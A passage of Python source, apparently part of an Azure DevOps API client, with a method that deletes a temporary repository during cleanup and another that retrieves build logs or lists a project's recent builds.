            if repo_id:
                try:
                    print(f"INFO: Cleaning up repository {repo_id}...")
                    repo_response = self.client._invoke_impl(
                        area="git",
                        resource="repositories",
                        api_version="7.0",
                        route_parameters={"repositoryId": repo_id},
                        method="DELETE",
                    )
                    if repo_response is not None:
                        print(f"INFO: Repository {repo_id} cleaned up")
                    else:
                        print(f"WARNING: Failed to cleanup repository {repo_id}")
                except Exception as e:
                    print(f"WARNING: Failed to cleanup repository {repo_id}: {e}")

        except Exception as e:
            print(f"WARNING: Cleanup failed: {e}")

    def _get_logs(self, project: str = None, build_id: str = None):
        try:
            if not project:
                print("ERROR: Project name is required")
                return

            if build_id:
                print(f"INFO: Retrieving build logs for build ID: {build_id}")
                try:
                    build_id_int = int(build_id)
                except ValueError:
                    print(f"ERROR: Invalid build ID format: {build_id}")
                    return

                response = self.client._invoke_impl(
                    area="build",
                    resource=f"builds/{build_id_int}",
                    api_version="7.1",
                )

                if response:
                    logs_response = self.client._invoke_impl(
                        area="build",
                        resource=f"builds/{build_id_int}/logs",
                        api_version="7.1",
                    )

                    if logs_response and "value" in logs_response:
                        logs = logs_response["value"]
                        print(
                            f"INFO: Found {len(logs)} log entries for build {build_id}"
                        )
                        DisplayManager.display_build_logs([response])
                    else:
                        print(f"INFO: No logs found for build {build_id}")
                else:
                    print(f"ERROR: Build {build_id} not found")
            else:
                print(f"INFO: Retrieving recent builds for project: {project}")
                response = self.client._invoke_impl(
                    area="build",
                    resource="builds",
                    api_version="7.1",
                    query_parameters={"project": project, "$top": "10"},
                )

                if response and "value" in response:
                    builds = response["value"]
                    print(f"INFO: Found {len(builds)} recent builds")
                    DisplayManager.display_build_logs(builds)
                else:
                    print("INFO: No builds found")

        except Exception as e:
            print(f"ERROR: Failed to get build logs: {e}")
